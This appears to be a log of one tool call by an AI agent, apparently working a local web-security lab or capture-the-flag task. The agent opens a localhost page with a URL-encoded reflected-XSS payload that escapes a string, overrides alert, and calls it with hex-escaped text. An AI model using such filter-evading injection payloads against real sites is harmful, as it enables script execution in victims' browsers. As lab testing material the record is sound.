# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, alert被重写为设置document.title，无阻塞，证明alert('XSS')被调用","directly_call_identifier":"alert_override_payload_verify","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-alert2","timeout":15,"url":"http://127.0.0.1:32778/page?name=%5C%22%3Balert%3Dfunction%28m%29%7Bdocument.title%3Dm%7D%3Balert%28%60%5Cx58%5Cx53%5Cx53%60%29%2F%2F"}}
```

